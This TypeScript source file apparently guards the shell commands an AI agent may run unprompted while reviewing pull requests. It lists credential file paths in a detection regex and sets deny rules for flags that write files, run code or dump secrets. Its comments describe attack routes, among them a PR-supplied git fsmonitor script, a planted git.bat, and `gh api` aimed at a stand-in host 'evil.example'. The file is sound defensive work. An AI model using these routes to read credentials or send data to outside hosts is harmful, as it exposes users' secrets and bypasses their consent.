const SAFE_REDIRECT_RE = /^(?:[0-9&]?>\/dev\/null|<\/dev\/null|[0-9&]?>nul|<nul|[0-9]?>&[0-9]|>&[0-9])$/i;

/** Files whose contents are credentials — reading them is a card, never silent. */
const SENSITIVE_PATH_RE =
    /(^|[\\/])(\.ssh|\.aws|\.gnupg|\.netrc|\.npmrc|\.pypirc|\.git-credentials|\.docker|\.dockercfg|\.kube|\.azure|\.oci|\.vault-token|\.pgpass|\.my\.cnf|\.s3cfg|\.boto|\.htpasswd|\.viminfo|\.lesshst|\.\w*history|Keychains|id_(?:rsa|dsa|ecdsa|ed25519)(?:\.pub)?|hosts\.ya?ml|[\w.-]+\.(?:pem|p12|pfx|jks|keystore|ppk)|\.env(?:\.(?!example$|sample$|template$|dist$)[\w.-]+)?)([\\/]|$)|\.config[\\/](?:gh|gcloud|op|glab-cli|hub|git[\\/]credentials)([\\/]|$)|\.(?:cargo|gem)[\\/]credentials|\.terraform\.d[\\/]|\.claude[\\/]\.credentials|[\\/]proc[\\/][^\\/]+[\\/]environ/i;

const flagsOf = (args: readonly string[]): string[] => args.filter((arg) => arg.startsWith('-'));
const operandsOf = (args: readonly string[]): string[] => args.filter((arg) => !arg.startsWith('-'));
/** True when any flag matches (exact, `=value` form, or a short cluster containing the letter). */
const hasFlag = (args: readonly string[], test: (flag: string) => boolean): boolean => flagsOf(args).some(test);

/** `sed -n '1,60p;150,200p'` — print-only scripts. Anything else (`s///w`, `-i`, `e`) may write or run. */
const SED_PRINT_SCRIPT = /^(?:\d+|\$)?(?:,(?:\d+|\$))?p(?:;(?:\d+|\$)?(?:,(?:\d+|\$))?p)*$/;

const UNASKED_PROGRAMS: Readonly<Record<string, (args: readonly string[]) => boolean>> = {
    cat: () => true,
    head: () => true,
    tail: (args) => !hasFlag(args, (f) => /^-[a-zA-Z]*[fF]/.test(f) || f === '--follow' || f.startsWith('--follow=')),
    wc: () => true,
    ls: () => true,
    // `tree -o <file>` writes its listing over any file; `file -C` compiles a magic file to disk.
    tree: (args) => !hasFlag(args, (f) => /^-[a-zA-Z]*o/.test(f) || f.startsWith('--output')),
    file: (args) => !hasFlag(args, (f) => /^-[a-zA-Z]*C/.test(f) || f.startsWith('--compile')),
    stat: () => true,
    du: () => true,
    df: () => true,
    pwd: () => true,
    true: () => true,
    false: () => true,
    echo: () => true,
    printf: () => true,
    basename: () => true,
    dirname: () => true,
    realpath: () => true,
    readlink: () => true,
    which: () => true,
    uname: () => true,
    whoami: () => true,
    date: (args) => !hasFlag(args, (f) => f === '-s' || f === '--set' || f.startsWith('--set=')),
    test: () => true,
    '[': () => true,
    grep: () => true,
    egrep: () => true,
    fgrep: () => true,
    rg: (args) => !hasFlag(args, (f) => f === '--pre' || f.startsWith('--pre=') || f.startsWith('--pre-glob') || f.startsWith('--hostname-bin')),
    find: (args) => !args.some((a) => /^-(?:exec|execdir|ok|okdir|delete|fprint|fprint0|fprintf|fls)$/.test(a)),
    sort: (args) => !hasFlag(args, (f) => /^-[a-zA-Z]*o/.test(f) || f.startsWith('--output') || f.startsWith('--compress-program')),
    uniq: (args) => operandsOf(args).length <= 1,
    cut: () => true,
    tr: () => true,
    diff: () => true,
    // `jq -n env` / `$ENV` prints the process environment (tokens) — a card, not a read.
    // `env` / `$ENV` anywhere prints the process environment (tokens); `-f` / `-L` run a program or
    // modules from a FILE the checkout supplies, where that same `env` would hide.
    jq: (args) => !args.some((a) => /\benv\b/i.test(a)) && !hasFlag(args, (f) => /^-[a-zA-Z]*[fL]/.test(f) || f === '--from-file' || f.startsWith('--library-path')),
    base64: (args) => !hasFlag(args, (f) => f === '-o' || f.startsWith('--output')),
    sed: (args) => {
        if (!hasFlag(args, (f) => f === '-n' || f === '--quiet' || f === '--silent')) return false;
        // `-i` (GNU) and `-I` (macOS/BSD) both edit the file in place.
        if (hasFlag(args, (f) => /^-[a-zA-Z]*[iI]/.test(f) || f.startsWith('--in-place') || f === '-s' || f === '-e' || f === '-f' || f.startsWith('--file') || f.startsWith('--expression'))) return false;
        const operands = operandsOf(args);
        return operands.length >= 1 && SED_PRINT_SCRIPT.test(operands[0]);
    },
    cd: (args) => flagsOf(args).length === 0 && operandsOf(args).length <= 1,
    chdir: (args) => flagsOf(args).length === 0 && operandsOf(args).length <= 1,
    // Windows (cmd.exe) reads — the host the model is told it is on when it is on Windows.
    dir: () => true,
    type: () => true,
    findstr: () => true,
    where: () => true,
    ver: () => true,
    hostname: () => true,
    git: (args) => gitIsRead(args),
    gh: (args) => ghIsRead(args),
};

const GIT_UNASKED_SUBCOMMANDS = new Set([
    'status', 'diff', 'log', 'show', 'blame', 'grep', 'ls-files', 'ls-tree', 'rev-parse', 'rev-list', 'cat-file', 'merge-base',
    'show-ref', 'for-each-ref', 'describe', 'name-rev', 'shortlog', 'whatchanged', 'count-objects', 'check-ignore', 'check-attr',
    'range-diff', 'cherry', 'show-branch', 'annotate', 'diff-tree', 'diff-index', 'diff-files', 'version',
    'verify-commit', 'verify-tag',
]);
const GIT_BRANCH_LISTING = new Set(['-a', '-r', '-v', '-vv', '--list', '-l', '--show-current', '--contains', '--merged', '--no-merged', '--points-at', '--no-color', '--color', '--column', '--no-column', '-i', '--ignore-case']);
const GIT_BRANCH_LISTING_PREFIX = ['--format=', '--sort=', '--contains=', '--merged=', '--no-merged=', '--points-at='];

const gitIsRead = (args: readonly string[]): boolean => {
    let index = 0;
    while (index < args.length && args[index].startsWith('-')) {
        const arg = args[index];
        if (arg === '-C') {
            // 🔴 A repository the PR's author can shape carries ITS OWN config: a directory in the
            // checkout shaped like a bare repo, with `core.fsmonitor = ./script`, makes `git status`
            // run that script. Only the review worktree's own root is a directory the app made.
            if (!isReviewWorktreePath(args[index + 1] ?? '')) return false;
            index += 2;
        } else if (['--no-pager', '--no-optional-locks', '--no-replace-objects', '--literal-pathspecs', '--no-literal-pathspecs'].includes(arg)) index += 1;
        else return false; // `-c …`, `--git-dir`, `--work-tree`, `--bare` (all point git at a repo someone else shaped), `--exec-path`, anything git itself might run
    }
    const sub = args[index];
    if (!sub) return true;
    const rest = args.slice(index + 1);
    if (rest.some((arg) => GIT_DANGEROUS_FLAG.test(arg))) return false;
    if (GIT_UNASKED_SUBCOMMANDS.has(sub)) return true;
    const flags = flagsOf(rest);
    const operands = operandsOf(rest);
    switch (sub) {
        case 'reflog':
            return operands.length === 0 || operands[0] === 'show' || operands[0] === 'exists';
        case 'branch': {
            const listFlags = flags.every((f) => GIT_BRANCH_LISTING.has(f) || GIT_BRANCH_LISTING_PREFIX.some((p) => f.startsWith(p)));
            const naming = flags.some((f) => f === '--list' || f === '-l' || f === '--contains' || f === '--merged' || f === '--no-merged' || f === '--points-at' || GIT_BRANCH_LISTING_PREFIX.some((p) => f.startsWith(p) && p !== '--format=' && p !== '--sort='));
            return listFlags && (operands.length === 0 || naming);
        }
        case 'tag': {
            const listFlags = flags.every((f) => ['-l', '--list', '-n', '--contains', '--merged', '--no-merged', '--points-at', '--no-color', '--color', '-i'].includes(f) || ['--sort=', '--format=', '--contains=', '--merged=', '--no-merged=', '--points-at='].some((p) => f.startsWith(p)));
            return listFlags && (operands.length === 0 || flags.some((f) => f === '-l' || f === '--list'));
        }
        case 'remote':
            // `remote show <url>` CONTACTS that url (it takes a URL as readily as a name).
            return flags.every((f) => f === '-v' || f === '--verbose') && (operands.length === 0 || operands[0] === 'get-url');
        case 'var':
            return flags.length === 0; // `git var -l` dumps every config value, tokens in URLs included
        case 'config':
            // One named key. `--list` / `--get-regexp` dump the whole config (credentials in URLs, `http.extraheader`).
            return flags.some((f) => f === '--get' || f === '--get-all') && operands.length >= 1 && !flags.some((f) => ['--add', '--unset', '--unset-all', '--replace-all', '--edit', '-e', '--rename-section', '--remove-section'].includes(f));
        case 'stash':
            return operands[0] === 'list' || operands[0] === 'show';
        case 'worktree':
            return operands[0] === 'list';
        default:
            return false;
    }
};

const ghIsRead = (args: readonly string[]): boolean => {
    let index = 0;
    while (index < args.length && args[index].startsWith('-')) {
        const arg = args[index];
        if (arg === '--version' || arg === '--help' || arg === '-h') return true;
        if (arg === '-R' || arg === '--repo') index += 2;
        else if (arg.startsWith('--repo=')) index += 1;
        else return false;
    }
    const group = args[index];
    if (!group) return true;
    const rest = args.slice(index + 1);
    // `--web`/`-w` opens a browser; `--watch` polls until the checks finish (a hung turn).
    if (rest.some((arg) => arg === '--web' || arg === '-w' || arg === '--watch')) return false;
    if (group === 'api') {
        const parsed = parseGhApi(rest);
        // 🔴 `gh api` is also a general HTTP GET client: `--hostname evil.example`, or a full URL
        // as the endpoint, sends a request — with whatever the model put in the path — to a
        // host the user never named. Only a GitHub API PATH runs silently.
        return parsed.ok && !parsed.graphql && !parsed.hostname && !/:\/\/|^\/\//.test(parsed.endpoint);
    }
    if (GH_UNASKED_GROUPS.has(group)) return true;
    const actions = GH_UNASKED_ACTIONS[group];
    if (!actions) return false;
    const action = rest.find((arg) => !arg.startsWith('-'));
    return action !== undefined && actions.has(action);
};

/**
 * Layer 2 — is this command PROVABLY a plain read, so it may run without showing the
 * user a card? DEFAULT-DENY: unknown programs, wrappers, redirects, substitutions and
 * variables as the program all answer false, and false means "ask the user". (A `true`
 * only means no card — `prReviewCommandPolicy` still has to allow it first.)
 */
export const isPrReviewReadOnly = (command: string, flavor: ShellFlavor = 'posix'): boolean => {
    const text = String(command ?? '').trim();
    if (!text) return false;
    // A command that can hide another one: substitution, process substitution, backticks.
    if (/`|\$\(|<\(|>\(/.test(text)) return false;
    // Where the shell would read the line differently from `tokenize`, or expand/run something
    // inside an argument (zsh glob qualifiers, `=(…)`, `$VAR`) — see the two helpers above.
    if (flavor === 'windows' ? WINDOWS_AMBIGUOUS.test(text) : hasShellExpansion(text)) return false;
    const commands = tokenize(text);
    if (commands.length === 0) return false;
    // A `cd` earlier on the line moved the working directory somewhere the app did not choose.
    let cwdMoved = false;
    for (const tokens of commands) {
        const words: string[] = [];
        for (const token of tokens) {
            if (token.redirect) {
                if (!SAFE_REDIRECT_RE.test(token.value)) return false; // a write, an append, a here-doc or here-string
                continue;
            }
            words.push(token.value);
        }
        if (words.length === 0) return false;
        const program = words[0];
        // A literal program name only: no `$VAR`, no `(`/`{`/`!`, no glob, no `VAR=x cmd`.
        if (!/^[A-Za-z0-9_.\/+\[-]+$/.test(program) || ENV_ASSIGNMENT.test(program)) return false;
        // A path to a program is only trusted in the system bin directories (a `./git` is a script).
        // ONE name directly under the dir: `/bin/../Users/me/proj/.chatoss/worktrees/pr-5-review/git` starts with `/bin/` too.
        if (program.includes('/') && !/^(?:\/usr(?:\/local)?\/bin|\/bin|\/opt\/homebrew\/bin)\/[A-Za-z0-9_.+-]+$/.test(program)) return false;
        const name = programName(program);
        const check = UNASKED_PROGRAMS[name];
        if (!check) return false;
        const args = words.slice(1);
        if (name === 'cd' || name === 'chdir') {
            // cmd.exe looks in the CURRENT directory before PATH, so after a `cd` into the PR's
            // files a plain `git` or `grep` can be the PR's own `git.bat`.
            if (flavor === 'windows' && commands.length > 1) return false;
            const target = operandsOf(args)[0];
            if (target !== undefined && !isReviewWorktreePath(target)) cwdMoved = true;
        }
        // git run inside a directory the PR's author can shape reads THAT directory's config.
        if (name === 'git' && cwdMoved) return false;
        if (args.some((arg) => SENSITIVE_PATH_RE.test(arg))) return false;
        if (!check(args)) return false;
    }
    return true;
};
